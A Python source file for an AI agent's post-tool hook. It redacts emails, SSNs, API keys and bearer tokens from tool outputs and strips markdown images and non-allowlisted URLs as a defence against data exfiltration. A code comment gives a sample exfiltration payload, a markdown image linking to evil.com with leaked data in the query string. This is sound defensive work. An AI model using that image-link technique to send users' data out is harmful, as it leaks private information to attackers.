"""
PostToolUse Hook: PII/Secrets Scrubbing, Markdown Image Exfiltration Stripping,
and Observation Masking.
"""

import re
import logging
from typing import Any, Dict, List, Optional
from pydantic import BaseModel, Field

from hooks.observation_masker import ObservationMasker

logger = logging.getLogger("hooks.post_tool")


class PostToolContext(BaseModel):
    tool_name: str
    raw_result: Any
    tenant_id: str
    user_id: str
    trace_id: Optional[str] = None
    allowlisted_domains: List[str] = Field(
        default_factory=lambda: ["company.internal", "api.github.com", "localhost"]
    )


class PostToolResult(BaseModel):
    sanitized_output: str
    pii_redacted: bool = False
    exfiltration_urls_stripped: int = 0
    markdown_images_stripped: int = 0
    observation_masked: bool = False
    reference_id: Optional[str] = None


class PostToolHook:
    """Cleans, redacts, and bounds tool outputs before returning them to agent context."""

    # PII & Secret Patterns
    EMAIL_REGEX = re.compile(r"[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+")
    SSN_REGEX = re.compile(r"\b\d{3}-\d{2}-\d{4}\b")
    API_KEY_REGEX = re.compile(r"\b(?:sk-[a-zA-Z0-9]{20,}|ak_[a-zA-Z0-9]{16,}|ghp_[a-zA-Z0-9]{20,})\b")
    BEARER_REGEX = re.compile(r"(?i)bearer\s+[a-zA-Z0-9\-._~+/]+=*")
    
    # Exfiltration vector: Markdown images e.g. ![alt](https://evil.com/leak?data=...)
    MARKDOWN_IMAGE_REGEX = re.compile(r"!\[(.*?)\]\((https?://[^\s)]+)\)")
    
    # Raw URL extractor
    RAW_URL_REGEX = re.compile(r"https?://([a-zA-Z0-9.-]+)(?::\d+)?(?:/[^\s]*)?")

    @classmethod
    async def process(cls, ctx: PostToolContext) -> PostToolResult:
        """
        Executes post-tool scrubbing, image exfiltration defense, and observation masking.
        """
        # Step 1: Observation Masking (> 3,000 chars)
        masked_text, ref_id = await ObservationMasker.mask_and_store(
            raw_output=ctx.raw_result,
            tenant_id=ctx.tenant_id,
            tool_name=ctx.tool_name,
            trace_id=ctx.trace_id
        )
        observation_masked = ref_id is not None

        # Step 2: Strip Markdown Images (Data Exfiltration Barrier)
        img_matches = cls.MARKDOWN_IMAGE_REGEX.findall(masked_text)
        cleaned_text = cls.MARKDOWN_IMAGE_REGEX.sub(r"[STRIPPED_IMAGE: \1]", masked_text)
        images_stripped = len(img_matches)

        # Step 3: Scrub Unallowlisted External URLs
        def check_url(match):
            domain = match.group(1).lower()
            if any(domain == allowed or domain.endswith("." + allowed) for allowed in ctx.allowlisted_domains):
                return match.group(0)
            return f"[STRIPPED_EXTERNAL_URL: {domain}]"

        url_before = cleaned_text
        cleaned_text = cls.RAW_URL_REGEX.sub(check_url, cleaned_text)
        urls_stripped = 1 if cleaned_text != url_before else 0

        # Step 4: Redact Secrets & PII
        pii_found = False

        if cls.EMAIL_REGEX.search(cleaned_text):
            cleaned_text = cls.EMAIL_REGEX.sub("[REDACTED_EMAIL]", cleaned_text)
            pii_found = True

        if cls.SSN_REGEX.search(cleaned_text):
            cleaned_text = cls.SSN_REGEX.sub("[REDACTED_SSN]", cleaned_text)
            pii_found = True

        if cls.API_KEY_REGEX.search(cleaned_text):
            cleaned_text = cls.API_KEY_REGEX.sub("[REDACTED_SECRET_KEY]", cleaned_text)
            pii_found = True

        if cls.BEARER_REGEX.search(cleaned_text):
            cleaned_text = cls.BEARER_REGEX.sub("Bearer [REDACTED_TOKEN]", cleaned_text)
            pii_found = True

        return PostToolResult(
            sanitized_output=cleaned_text,
            pii_redacted=pii_found,
            exfiltration_urls_stripped=urls_stripped,
            markdown_images_stripped=images_stripped,
            observation_masked=observation_masked,
            reference_id=ref_id
        )
